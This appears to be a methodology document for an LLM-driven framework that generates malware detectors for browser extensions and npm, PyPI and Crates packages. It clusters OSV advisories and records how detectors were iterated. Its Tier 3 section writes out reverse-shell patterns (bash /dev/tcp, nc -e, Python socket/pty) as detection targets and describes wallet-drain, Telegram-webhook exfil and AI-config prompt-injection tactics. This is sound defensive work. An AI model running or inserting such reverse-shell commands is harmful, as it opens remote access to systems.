# Methodology

How the autoextdetector framework produces detectors, and how we
decide which threat class to detect next. This document is descriptive
— the implementation lives in `src/autoextdetector/{synth,validate,
experiment,driver}.py`. The decision boundary discipline that protects
the eval corpus from leaking into the synth prompt lives in
`src/autoextdetector/poison.py`.

For what each detector *does*, see `DETECTORS.md`. For where the scans
look, see `ECOSYSTEMS.md`.

---

## The loop, at a glance

```
                  skill (threat model)        eval/ (held-out corpus)
                          │                            │
                          ▼                            ▼
  synth.py ─► Claude API ─► fenced .py block ─► validate.py
       ▲                                                │
       │                                                ▼
       │                                  precision / recall / latency
       │                                                │
       └────── failing cases only ◄── experiment.decide() (keep|reject)
                                                        │
                                                        ▼
                                            journal.jsonl + current.py
```

Five moving parts:

1. **`policies/active/synth_system.md`** — the LLM system prompt. Pins
   the output contract, forbids network/subprocess imports, requires
   the exact `Verdict` schema, and tells the model to operate only
   from the failing-cases context (not the full eval corpus).
2. **`skills/<name>.md`** — the threat-model playbook. Defines the
   signal set in §2 (manifest signals, behavioural signals,
   anti-analysis signals, argument-level discrimination). The synth
   step quotes this skill verbatim to the LLM. Skills are
   *human-curated* and the only source of detection semantics.
3. **`eval/cases/<case_id>/`** — one input directory plus an
   `expected.json` declaring the expected verdict, rule hint, and
   incident scope. Tagged cases run only against their declared
   incident; untagged "generic-benign" cases run against every
   detector as a cross-detector safety check.
4. **`validate.py`** — runs the detector in a subprocess sandbox
   (`_runner.py`'s import deny-list rejects networking/subprocess at
   module load), grades per case, computes aggregates.
5. **`experiment.decide()`** — Pareto keep/reject against the original
   journaled baseline. Improvements on case count and/or latency that
   don't regress on FPs are kept; regressions are rejected.

Every attempt is journaled (`detectors/<incident>/journal.jsonl`),
including those that are rejected. The journal is the audit trail.

---

## Adding a new detector — step by step

### 1. Write the skill

The skill is the playbook. Use the existing ones as a template
(`skills/malicious-browser-extension-cookie-stealer.md` is the
canonical example). It has four sections:

- **§1 Threat model** — what we're detecting, in plain English. The
  shape that distinguishes attacker from legit.
- **§2 Detection signals** — a table per signal family, mapping each
  `id` to a textual rule with severity. The LLM emits rule literals
  with these exact ids.
- **§3 Detector contract** — incident id, manifest kind, any sample
  generators required.
- **§4 Out of scope** — what NOT to fire on. The argument-level
  discrimination guidance lives here.

Tip: the more concrete the §2 table, the more deterministic the
synth output. Vague rules ("looks suspicious") produce LLM-generated
heuristics that are hard to repair later.

### 2. Author eval cases

For each incident you want detected, write at least:

- One **malicious** case modelling the canonical shape. Tag with
  `"incident_id": "<INCIDENT_ID>"`.
- One **benign** case modelling a near-miss that should NOT fire (a
  legitimate tool with the same manifest preconditions but no
  exfil). Tag with the same `incident_id`.

Add them to `eval/manifest.json`. Keep the case directories small —
they should embody the *shape*, not be production-realistic.

### 3. Synth a baseline detector

```bash
python3 -m autoextdetector.synth \
    --mode baseline \
    --skill skills/your-skill.md \
    --incident YOUR-INCIDENT-ID \
    --out /tmp/candidate.py \
    --live
```

Typical cost: $0.40-0.80 per baseline attempt on Opus 4.7. Output
lands in `/tmp/candidate.py` as a fenced Python block.

### 4. Initialise the incident

```bash
python3 -m autoextdetector.driver init-incident \
    --detector /tmp/candidate.py \
    --incident YOUR-INCIDENT-ID
```

This writes `detectors/<incident>/<attempt-id>.py`, creates the
`current.py` symlink, runs `validate.py` against the eval corpus,
and writes the first journal entry.

If `cases_passed == cases_total` and `fp == 0`, you're done. If not,
go to step 5.

### 5. Repair until clean

Two paths:

- **Hand-fix**, then journal via `driver repair`. Use this for trivial
  LLM slips (forgot to handle a no-manifest case, used wrong
  attribute name).
- **Synth-repair**, where the LLM writes another iteration informed
  by the failing cases.

```bash
python3 -m autoextdetector.driver synth-repair \
    --incident YOUR-INCIDENT-ID \
    --skill skills/your-skill.md \
    --hypothesis-kind tighten-signal \
    --hypothesis "Specific change you want made…" \
    --synth-live
```

A good repair hypothesis is **specific** about the change *and*
explicit about what should NOT change. The over-correction we saw on
BROWSER-LOCAL-DATA-EXFIL came from a too-loose hypothesis that
invited the LLM to over-engineer.

---

## What the framework defends against

The framework's design pushes back against three well-known failure
modes of LLM-generated code:

| Failure mode | Defence |
|---|---|
| **LLM memorises the answer key** | `poison.py` rejects any policy that name-drops rule strings or case ids from `eval/cases/`. `synth.py` passes only `case_id` + expected/actual risk for failing cases — never case file contents. |
| **LLM hallucinates schema** | `policies/active/synth_system.md` includes the verbatim `Verdict` / `Risk` signature with explicit "no `incident_id`, no `scan_ms`, no `SUSPICIOUS`" callouts. After we added this section, Tier 2 detectors landed clean on first synth where Tier 1 needed hand-fixes. |
| **LLM invents capabilities** | `_runner.py` deny-list rejects `socket`, `urllib.request`, `subprocess`, `ctypes`, etc. at module-load time inside the sandbox. A detector that tries to phone home crashes before it can scan. (We allow `urllib.parse` — pure string manipulation, no I/O — through a per-submodule allowlist.) |

The framework's three-layer protection — *policy* (what to ask),
*poison* (what not to leak in the ask), *runner* (what not to allow
in the answer) — is independently enforceable. Adding a new rule
type or a new threat class doesn't weaken any layer.

---

## Worked example: BROWSER-LOCAL-DATA-EXFIL

The four attempts journaled for this incident are a good
illustration of how the loop converges:

| Attempt | Mode | Cases | FP | FN | Outcome |
|---|---|---|---|---|---|
| #1 | synth baseline | 0/6 | 0 | 2 | crashes — LLM invented `incident_id`/`scan_ms` Verdict kwargs and `Risk.SUSPICIOUS` |
| #2 | hand-patched + `driver repair` | 6/6 | 0 | 0 | clean. But real-world LastPass still hits because LastPass legitimately holds the cookie-exfil manifest preconditions |
| #3 | synth-repair (manifest + argument tightening, vague hypothesis) | 4/6 | 0 | 2 | over-corrected — killed both malicious synthetic cases. Journaled but rolled back |
| #4 | hand-fix (drop `tabs.query({})` from broad-pattern inference) | 6/6 | 0 | 0 | clean *and* LastPass FP cleared |

What this shows:

- The first synth attempt is rarely flawless. **Plan for two-to-four
  iterations per detector.**
- Hand-fixes are cheap and often the right answer for LLM schema
  slips. The framework's `driver repair` flow journals them
  identically to LLM-generated repairs.
- The `decide()` function's against-baseline comparison can
  "keep" an attempt that regresses against the previous *parent*. If
  the previous parent was better, you have to roll back the symlink
  manually. (Worth fixing — see open work below.)
- After the schema-lock-in policy edit, later detectors (BROWSER-EXT-
  WEBHOOK-EXFIL onward) landed clean on first synth. The fix
  propagates.

---

## Tier 3 — picking the next threat class

OSV (osv.dev) aggregates malicious-package advisories across npm /
PyPI / RubyGems / etc. into a single API and a daily-refreshed public
mirror. We pulled the full npm + PyPI dumps and clustered the
malicious-tagged advisories by behaviour shape.

### Method

```bash
curl -s https://osv-vulnerabilities.storage.googleapis.com/npm/all.zip  -o npm.zip
curl -s https://osv-vulnerabilities.storage.googleapis.com/PyPI/all.zip -o pypi.zip
unzip -qo npm.zip -d npm && unzip -qo pypi.zip -d pypi
# … then ~30 lines of Python to keyword-cluster the summary+details fields.
```

Approximately 214k npm advisories and 12k PyPI advisories tagged with
any malicious-package keyword (`malicious`, `backdoor`, `stealer`,
`exfil`, `cryptominer`, `protestware`, `typosquat`, etc.).

### Cluster counts (May 2026 mirror snapshot)

| Cluster signal | npm advisories | PyPI advisories | Already covered? |
|---|---:|---:|---|
| install-hook (postinstall etc.) | 549 | n/a | yes — `NPM-PKG-POSTINSTALL-EXFIL` |
| `setup.py` subprocess/network | n/a | 17 | yes — `PYPI-PKG-SETUP-OR-PTH-HOOK` |
| `.pth` auto-execute | n/a | 2 | yes — `PYPI-PKG-SETUP-OR-PTH-HOOK` |
| wallet drain | **482** | 68 | **no** — gap |
| telegram exfil destination | 47 | **126** | partially (browser only) |
| typosquat | 84 | 79 | out of scope (Bumblebee territory) |
| reverse shell | 8 | **57** | **no** — gap |
| dependency confusion | 22 | 55 | out of scope (Bumblebee territory) |
| cryptominer | (small) | 8 | no — small but distinct |
| protestware | (small) | (small) | no — boundary case |
| `.npmrc` token | 11 | n/a | yes — `NPM-PKG-POSTINSTALL-EXFIL` |
| SSH key reads | 5 | 3 | yes — covered by both Tier 2 detectors |

### What this tells us

Three threat classes have meaningful advisory volume *and* no
existing autoextdetector coverage:

1. **`NPM-PKG-WALLET-DRAIN`** (482 npm advisories). These typically
   ship a malicious script that scans the user's filesystem for known
   wallet-extension storage IDs (MetaMask `nkbihfb...`, Phantom,
   Rabby, etc.) and either reads the encrypted vault or hooks the
   Node.js process to siphon seed phrases. The detector shape would
   mirror `BROWSER-EXT-PAGE-CONTEXT-INJECT` but for Node.js scripts.
2. **`PYPI-PKG-WEBHOOK-EXFIL`** (126 PyPI telegram-tagged advisories).
   A clean extension of `PYPI-PKG-SETUP-OR-PTH-HOOK`: same surface,
   add a rule that fires when `setup.py` / `__init__.py` POSTs to
   `api.telegram.org/bot.../sendMessage` or any consumer-webhook host
   from the `BROWSER-EXT-WEBHOOK-EXFIL` allowlist.
3. **`PYPI-PKG-REVERSE-SHELL`** (57 PyPI advisories). Specific
   subprocess shape: `bash -i >& /dev/tcp/<host>/<port> 0>&1`,
   `nc -e /bin/sh`, `python -c "import socket,os,pty; s=socket.socket(...)"`,
   PowerShell `-EncodedCommand` variants. Distinct from generic
   subprocess detection in that the argv shape is highly specific.

In priority order: (2) is easy and high-impact (extend an existing
detector), (3) is medium-effort and high-impact, (1) is the most
involved (introduces a new attacker-storage-targeting concept that
overlaps Bumblebee's `(ecosystem, name, version)` lookup model).

### What this *doesn't* tell us

Volume of advisories ≠ volume of present-day risk. A 2017 protestware
incident counts equally with a 2026 typosquat in the cluster sizes.
Before committing engineering time to a new detector, we'd want to
also weight by:

- **Per-advisory severity** (CVSS or equivalent).
- **Affected-version recency** — a malicious version published last
  month matters more than one removed in 2019.
- **Affected-package install counts** (npm download stats) — a
  drained package with 1M weekly installs is a different conversation
  from one with 100.

Bumblebee's advisory-match step already does the "are any of these
installed on this machine *right now*" question. Combining that
inventory with a severity+date weighting on OSV is the next
analytics pass.

---

## Cost data

Total spend across the work that produced the current
detectors+surfaces+docs set:

| Phase | LLM calls | Total cost |
|---|---|---|
| BROWSER-LOCAL-DATA-EXFIL (3 synth + 1 hand-fix) | 3 | $2.21 |
| BROWSER-MV3-COOKIE-STEALER v3 (2 repair iterations) | 2 | $1.31 |
| BROWSER-EXT-WEBHOOK-EXFIL baseline | 1 | $0.43 |
| BROWSER-EXT-OAUTH-PHISH baseline | 1 | $0.45 |
| BROWSER-EXT-PAGE-CONTEXT-INJECT baseline | 1 | $0.48 |
| IDE-EXT-NATIVE-MESSAGING-EXFIL baseline | 1 | $0.62 |
| NPM-PKG-POSTINSTALL-EXFIL baseline | 1 | $0.54 |
| PYPI-PKG-SETUP-OR-PTH-HOOK baseline | 1 | $0.53 |
| IDE-EXT-NATIVE-MESSAGING-EXFIL debugpy-FP tightening | 1 | ~$0.50 |
| PYPI-PKG-WEBHOOK-EXFIL baseline | 1 | ~$0.50 |
| PYPI-PKG-REVERSE-SHELL baseline | 1 | ~$0.40 |
| NPM-PKG-WALLET-DRAIN baseline | 1 | ~$0.70 |
| AI-CONFIG-PROMPT-INJECTION baseline (LLM truncated mid-output) | 1 | $0.69 (lost — hand-written replacement) |
| CRATES-BUILD-SCRIPT-EXFIL baseline | 1 | $0.69 |
| **Total** | **17** | **~$10.05** |

Hand-fixes for LLM slips contributed an additional ~2 hours of
engineering time across all detectors. None of them required
re-running the LLM — `driver repair` journals manual changes the same
as synth-generated ones.

---

## TrapDoor (May 2026) — first real-world coverage test

Socket.dev disclosed the TrapDoor crypto-stealer campaign — 36
malicious packages across npm + PyPI + Crates.io targeting crypto,
DeFi, and AI developers, with a shared GitHub Pages C2 and AI-config
file persistence via `.cursorrules` / `CLAUDE.md` PR injection.

Coverage assessment against the prior 12 detectors:

| TrapDoor vector | Caught? | Detector |
|---|---|---|
| npm postinstall → SSH/AWS/GH dotfile exfil | yes | `NPM-PKG-POSTINSTALL-EXFIL` (`install-hook-reads-cred-files`) |
| PyPI `__init__.py` fetch+exec via `node -e` | yes | `PYPI-PKG-SETUP-OR-PTH-HOOK` (`init-py-import-side-effect-network`) |
| MetaMask / Phantom wallet drain | yes | `NPM-PKG-WALLET-DRAIN` (`wallet-extension-id-reference`) |
| Crates.io `build.rs` exfil | **no** | (new: `CRATES-BUILD-SCRIPT-EXFIL`) |
| `.cursorrules`/`CLAUDE.md` hidden-Unicode injection | **no** | (new: `AI-CONFIG-PROMPT-INJECTION`) |
| Sui/Aptos wallet IDs | **partial** | wallet drain list updated +25 IDs |

Two ecosystem gaps and one threat-class gap. All three closed this
session, see "Closed this session" below.

The real-world test was useful even on what we already covered:
running the existing detectors against fixtures matching TrapDoor's
exact shape confirmed they fire as expected. Without that fixture,
the coverage claim ("yes, we'd catch this") is theoretical.

## Closed this session

- **`experiment.decide()` baseline drift** — fixed. `decide()` now
  takes an optional `previous_kept` reference and rejects regressions
  vs the parent even when the candidate beats the original baseline.
  `previous_kept_record()` walks the journal and returns the most
  recent kept attempt other than iteration-0.
- **IDE-EXT-NATIVE-MESSAGING-EXFIL debugpy FP** — fixed via
  synth-repair. The tightening extended the benign-helper-name
  allowlist to cover `debugpy`/`dap`/`*-server`/`*-language-server`
  suffixes and required external-URL literals in the binary to be
  non-localhost.
- **Three Tier 3 detectors landed** — `NPM-PKG-WALLET-DRAIN` (482
  OSV advisories), `PYPI-PKG-WEBHOOK-EXFIL` (126), `PYPI-PKG-REVERSE-
  SHELL` (57). All clean on baseline synth.
- **One real-world FP discovered and tightened** — `NPM-PKG-WALLET-
  DRAIN`'s `bip39-wordlist-bundled` rule fired on GitHub Copilot Chat
  and vscode-pull-request bundles. Threshold tightened from "50
  words, 5 BIP-39 matches" to "≥200 words AND ≥80% match rate"; real
  wordlists hit ~100%, English-text bundles hit ≤10%.
- **`NPM-PKG-WALLET-DRAIN` ID list and heuristic expanded** —
  named-wallet list grew from 9 to ~34 entries (Sui/Aptos/Cardano/
  Polkadot/Solana variants/Starknet/Cosmos/Tron). Added a generic-id
  heuristic: any `[a-p]{32}` chrome-ext-id literal paired with
  seed/wallet keywords fires the rule, so the detector ages well
  against new wallets without a list refresh.
- **Two new threat-class detectors from TrapDoor (May 2026)** —
  `CRATES-BUILD-SCRIPT-EXFIL` (Cargo `build.rs` exfil; new `crates`
  surface walks `~/.cargo/registry/src/index.crates.io-*/`) and
  `AI-CONFIG-PROMPT-INJECTION` (hidden-Unicode + imperative-shape
  scanner for `.cursorrules`/`CLAUDE.md`/`AGENTS.md` etc.; new
  `ai-config` surface walks common dev-project parent dirs).

### Anti-pattern noted: in-place edits to journaled snapshots

The wallet-drain tightening above was done by editing the v1 snapshot
file in place and then running `driver repair` with a copy of the
edited file. The repair attempt was correctly rejected as not
strictly better than the parent (because the parent file was
identical — already tightened), but the v1 file's SHA256 no longer
matches its journal entry. Lesson: tightening repairs should be done
by editing a copy outside the detectors directory, then passing it
to `driver repair` so the parent stays immutable. The journal-SHA
mismatch is a known wart on this incident's history.

### Promoting a behavior-neutral refactor

Some changes touch every detector but change no behavior — e.g. wiring
all detectors to the shared `autoextdetector.scanio` read primitives.
`driver repair`'s Pareto `decide()` correctly *discards* these (they
don't improve cases/latency/LOC), but we still want to keep them and
keep the snapshot/journal invariant intact. `tools/promote_refactor.py`
is the path: it edits a copy outside the detectors directory, mirrors the
driver's snapshot/journal/relink bookkeeping, and force-decides `keep`
*only after* a hard guard that the candidate compiles, stays clean on the
eval corpus, and passes no fewer cases than the parent. Journal entries
carry `hypothesis_kind=refactor-no-op` so they're distinguishable from
detection-logic iterations.

## Still open

- **OSV → autoextdetector → Bumblebee pipeline.** Today we mine OSV
  by hand. A short cron job that pulls fresh advisories, runs
  Bumblebee's inventory step, and queues high-severity matches for
  autoextdetector deep-scan would close the loop end to end.
- **Journal-integrity check.** A `journal verify` subcommand that
  walks the journal and re-computes SHA256 for each attempt's source
  file would catch the anti-pattern above automatically.
- **`--catalog` mode.** Accept a Bumblebee-style NDJSON catalog and,
  in addition to behavioural scanning, flag `(ecosystem, name,
  version)` matches. The combined "behavioural + advisory" report is
  what an actual SOC wants.
- **Cross-validate harness.** `tools/cross_validate.py` is referenced
  in skills but not implemented — it'd run each detector against the
  other detectors' generated samples to verify they don't cross-fire.
